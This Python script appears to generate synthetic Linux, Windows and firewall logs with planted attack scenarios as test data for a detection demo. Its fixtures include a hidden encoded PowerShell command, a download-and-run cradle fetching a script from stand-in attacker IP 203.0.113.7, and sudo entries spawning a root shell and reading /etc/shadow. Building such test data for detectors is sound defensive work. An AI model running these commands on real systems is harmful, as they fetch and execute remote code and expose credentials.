"""Generate realistic sample logs with attack scenarios buried in noise.

Produces three files in data/samples/ plus the geoip lookup table:

    auth.log               Linux ssh/sudo activity
    windows_events.jsonl   Windows Security event exports
    firewall.log           pfSense-style filterlog entries

Planted attack scenarios (documented so the demo is verifiable):

  A1  SSH brute force from 203.0.113.7 against web-01, ending in a
      SUCCESSFUL login as 'deploy'  -> TL-001 high + critical
  A2  Password spray from 198.51.100.23 across 8 usernames  -> TL-001 high
  A3  'a.reyes' logs in from San Antonio, then 41 minutes later from
      Kyiv  -> TL-002 impossible travel
  A4  Account 'svc_helpdesk2' created on DC-01 and added to Domain
      Admins 9 minutes later  -> TL-003 critical (backdoor admin)
  A5  Encoded, hidden-window PowerShell download cradle on WS-14
      -> TL-004 critical
  A6  Vertical port scan of 10.0.4.10 from 192.0.2.55, plus horizontal
      RDP sweep  -> TL-005 x2
  A7  Suspicious sudo: interactive root shell + /etc/shadow access
      -> TL-003 medium x2

Everything else is benign noise: successful logins during work hours,
routine sudo, normal firewall passes, ordinary process creations.
"""

from __future__ import annotations

import json
import random
from datetime import datetime, timedelta
from pathlib import Path

random.seed(1337)  # reproducible sample data

OUT = Path(__file__).resolve().parents[1] / "data" / "samples"
GEOIP = Path(__file__).resolve().parents[1] / "data" / "geoip.csv"
DAY = datetime(2026, 7, 3)

USERS = ["a.reyes", "j.nguyen", "m.okafor", "deploy", "s.patel",
         "k.williams", "c.zhang", "backup_ops"]
HOSTS_LINUX = ["web-01", "web-02", "app-01", "bastion"]
INTERNAL_IPS = [f"10.0.4.{i}" for i in range(10, 60)]

# Office/VPN egress (San Antonio), plus remote-work cities and attacker IPs
GEO_ROWS = [
    ("10.0.4.0/24",      "San Antonio (corp LAN)", "US", 29.4241, -98.4936),
    ("64.201.10.0/24",   "San Antonio",            "US", 29.4241, -98.4936),
    ("73.155.88.0/24",   "Austin",                 "US", 30.2672, -97.7431),
    ("98.180.12.0/24",   "Dallas",                 "US", 32.7767, -96.7970),
    ("185.220.101.0/24", "Kyiv",                   "UA", 50.4501, 30.5234),
    ("203.0.113.0/24",   "Amsterdam",              "NL", 52.3676, 4.9041),
    ("198.51.100.0/24",  "Singapore",              "SG", 1.3521, 103.8198),
    ("192.0.2.0/24",     "Sao Paulo",              "BR", -23.5505, -46.6333),
]


def ts(hour, minute, second=0):
    return DAY.replace(hour=hour, minute=minute, second=second)


def syslog(t: datetime, host: str, proc: str, msg: str, pid=None) -> str:
    p = f"[{pid}]" if pid else ""
    return f"{t.strftime('%b %e %H:%M:%S')} {host} {proc}{p}: {msg}"


def gen_geoip():
    lines = ["cidr,city,country,lat,lon"]
    for cidr, city, country, lat, lon in GEO_ROWS:
        lines.append(f"{cidr},{city},{country},{lat},{lon}")
    GEOIP.write_text("\n".join(lines) + "\n", encoding="utf-8")


# Each user works from ONE location per day (realistic), so benign
# logins never trip impossible-travel. Only the planted A3 scenario does.
USER_HOME_IP = {
    "a.reyes": "64.201.10.44",     # San Antonio office
    "j.nguyen": "64.201.10.51",    # San Antonio office
    "m.okafor": "73.155.88.12",    # Austin (remote)
    "deploy": "10.0.4.22",         # internal automation
    "s.patel": "98.180.12.9",      # Dallas (remote)
    "k.williams": "64.201.10.47",  # San Antonio office
    "c.zhang": "10.0.4.31",        # corp LAN
    "backup_ops": "10.0.4.40",     # internal service
}


def gen_auth_log() -> list[tuple[datetime, str]]:
    lines: list[tuple[datetime, str]] = []

    # --- benign noise: work-hours ssh logins + routine sudo ---
    for _ in range(140):
        t = ts(random.randint(7, 19), random.randint(0, 59), random.randint(0, 59))
        user = random.choice(USERS)
        host = random.choice(HOSTS_LINUX)
        ip = USER_HOME_IP[user]
        lines.append((t, syslog(t, host, "sshd",
                                f"Accepted publickey for {user} from {ip} "
                                f"port {random.randint(40000, 60000)} ssh2",
                                pid=random.randint(900, 9000))))
    for _ in range(35):
        t = ts(random.randint(8, 18), random.randint(0, 59), random.randint(0, 59))
        user = random.choice(USERS)
        host = random.choice(HOSTS_LINUX)
        cmd = random.choice([
            "/usr/bin/systemctl restart nginx",
            "/usr/bin/apt-get update",
            "/usr/bin/journalctl -u app.service",
            "/usr/bin/docker ps",
        ])
        lines.append((t, syslog(t, host, "sudo",
                                f"  {user} : TTY=pts/0 ; PWD=/home/{user} ; "
                                f"USER=root ; COMMAND={cmd}")))
    # scattered benign failures (typos)
    for _ in range(12):
        t = ts(random.randint(8, 18), random.randint(0, 59), random.randint(0, 59))
        user = random.choice(USERS)
        ip = USER_HOME_IP[user]
        lines.append((t, syslog(t, random.choice(HOSTS_LINUX), "sshd",
                                f"Failed password for {user} from {ip} "
                                f"port {random.randint(40000, 60000)} ssh2",
                                pid=random.randint(900, 9000))))

    # --- A1: brute force -> success against web-01 ---
    base = ts(2, 11)
    for i in range(14):
        t = base + timedelta(seconds=25 * i)
        u = random.choice(["root", "admin", "deploy"])
        prefix = "invalid user " if u == "admin" else ""
        lines.append((t, syslog(t, "web-01", "sshd",
                                f"Failed password for {prefix}{u} from "
                                f"203.0.113.7 port {51000 + i} ssh2", pid=1043)))
    t = base + timedelta(minutes=7)
    lines.append((t, syslog(t, "web-01", "sshd",
                            "Accepted password for deploy from 203.0.113.7 "
                            "port 51944 ssh2", pid=1043)))

    # --- A2: password spray across many users ---
    base = ts(4, 40)
    spray_users = ["a.reyes", "j.nguyen", "m.okafor", "s.patel",
                   "k.williams", "c.zhang", "backup_ops", "root"]
    for i, u in enumerate(spray_users):
        t = base + timedelta(seconds=40 * i)
        lines.append((t, syslog(t, "bastion", "sshd",
                                f"Failed password for {u} from 198.51.100.23 "
                                f"port {52000 + i} ssh2", pid=2210)))

    # --- A3: impossible travel for a.reyes ---
    t1 = ts(9, 5)
    lines.append((t1, syslog(t1, "bastion", "sshd",
                             "Accepted publickey for a.reyes from 64.201.10.44 "
                             "port 50412 ssh2", pid=3001)))
    t2 = ts(9, 46)
    lines.append((t2, syslog(t2, "bastion", "sshd",
                             "Accepted password for a.reyes from 185.220.101.9 "
                             "port 41320 ssh2", pid=3002)))

    # --- A7: suspicious sudo ---
    t = ts(22, 17)
    lines.append((t, syslog(t, "app-01", "sudo",
                            "  deploy : TTY=pts/2 ; PWD=/tmp ; USER=root ; "
                            "COMMAND=/bin/bash")))
    t = ts(22, 19)
    lines.append((t, syslog(t, "app-01", "sudo",
                            "  deploy : TTY=pts/2 ; PWD=/tmp ; USER=root ; "
                            "COMMAND=/usr/bin/cat /etc/shadow")))

    lines.sort(key=lambda x: x[0])
    return lines


def gen_windows() -> list[tuple[datetime, str]]:
    lines: list[tuple[datetime, str]] = []

    def rec(t, **kw):
        base = {"TimeCreated": t.isoformat(), "Channel": "Security"}
        base.update(kw)
        return (t, json.dumps(base))

    # benign logons + process activity (source IP consistent per user,
    # matching each user's single work location for the day)
    for _ in range(120):
        t = ts(random.randint(7, 19), random.randint(0, 59), random.randint(0, 59))
        user = random.choice(USERS)
        lines.append(rec(t, EventID=4624, Computer=random.choice(["DC-01", "FS-02", "WS-14", "WS-21"]),
                         TargetUserName=user,
                         IpAddress=USER_HOME_IP[user], LogonType=3))
    for _ in range(40):
        t = ts(random.randint(8, 18), random.randint(0, 59), random.randint(0, 59))
        proc = random.choice([
            r"C:\Windows\System32\svchost.exe",
            r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE",
            r"C:\Windows\System32\notepad.exe",
            r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        ])
        lines.append(rec(t, EventID=4688, Computer=random.choice(["WS-14", "WS-21"]),
                         SubjectUserName=random.choice(USERS),
                         NewProcessName=proc, CommandLine=f'"{proc}"',
                         ParentProcessName=r"C:\Windows\explorer.exe"))
    # benign admin PowerShell (single indicator — must NOT alert)
    t = ts(10, 22)
    lines.append(rec(t, EventID=4688, Computer="FS-02", SubjectUserName="m.okafor",
                     NewProcessName=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                     CommandLine='powershell.exe -NoProfile -File C:\\scripts\\backup.ps1',
                     ParentProcessName=r"C:\Windows\System32\taskeng.exe"))

    # --- A4: backdoor admin on DC-01 ---
    t = ts(3, 2)
    lines.append(rec(t, EventID=4720, Computer="DC-01",
                     TargetUserName="svc_helpdesk2", SubjectUserName="deploy"))
    t = ts(3, 11)
    lines.append(rec(t, EventID=4732, Computer="DC-01",
                     TargetUserName="svc_helpdesk2", SubjectUserName="deploy",
                     GroupName="Domain Admins"))

    # --- A5: malicious PowerShell download cradle on WS-14 ---
    t = ts(3, 24)
    cradle = ("powershell.exe -NoP -W Hidden -Enc "
              "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMA"
              "bABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAuAC4ALgA=")
    lines.append(rec(t, EventID=4688, Computer="WS-14", SubjectUserName="deploy",
                     NewProcessName=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                     CommandLine=cradle,
                     ParentProcessName=r"C:\Windows\System32\cmd.exe"))
    # second stage: IEX + DownloadString in clear
    t = ts(3, 26)
    lines.append(rec(t, EventID=4688, Computer="WS-14", SubjectUserName="deploy",
                     NewProcessName=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                     CommandLine=("powershell.exe -nop -w hidden -c \"IEX (New-Object "
                                  "Net.WebClient).DownloadString('http://203.0.113.7/s.ps1')\""),
                     ParentProcessName=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"))

    lines.sort(key=lambda x: x[0])
    return lines


def gen_firewall() -> list[tuple[datetime, str]]:
    lines: list[tuple[datetime, str]] = []

    def fw(t, action, iface, proto, src, dst, port):
        return (t, f"{t.strftime('%b %e %H:%M:%S')} fw-01 filterlog: "
                   f"{action},{iface},{proto},{src},{dst},{port}")

    # benign traffic
    for _ in range(220):
        t = ts(random.randint(0, 23), random.randint(0, 59), random.randint(0, 59))
        lines.append(fw(t, "pass", "lan", "tcp",
                        random.choice(INTERNAL_IPS), random.choice(INTERNAL_IPS),
                        random.choice([443, 80, 53, 445, 3306, 22])))
    # scattered benign blocks (not enough to alert)
    for _ in range(25):
        t = ts(random.randint(0, 23), random.randint(0, 59), random.randint(0, 59))
        lines.append(fw(t, "block", "wan", "tcp",
                        f"198.51.100.{random.randint(2, 250)}",
                        random.choice(INTERNAL_IPS),
                        random.choice([23, 445, 3389, 8080])))

    # --- A6a: vertical port scan of 10.0.4.10 ---
    base = ts(1, 33)
    ports = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445,
             993, 1433, 3306, 3389, 5432, 5900, 8080, 8443]
    for i, p in enumerate(ports):
        t = base + timedelta(seconds=9 * i)
        lines.append(fw(t, "block", "wan", "tcp", "192.0.2.55", "10.0.4.10", p))

    # --- A6b: horizontal RDP sweep ---
    base = ts(1, 50)
    for i in range(14):
        t = base + timedelta(seconds=12 * i)
        lines.append(fw(t, "block", "wan", "tcp", "192.0.2.55",
                        f"10.0.4.{20 + i}", 3389))

    lines.sort(key=lambda x: x[0])
    return lines


def main():
    OUT.mkdir(parents=True, exist_ok=True)
    gen_geoip()

    (OUT / "auth.log").write_text(
        "\n".join(l for _, l in gen_auth_log()) + "\n", encoding="utf-8")
    (OUT / "windows_events.jsonl").write_text(
        "\n".join(l for _, l in gen_windows()) + "\n", encoding="utf-8")
    (OUT / "firewall.log").write_text(
        "\n".join(l for _, l in gen_firewall()) + "\n", encoding="utf-8")

    print(f"Sample data written to {OUT}")
    print(f"GeoIP table written to {GEOIP}")


if __name__ == "__main__":
    main()
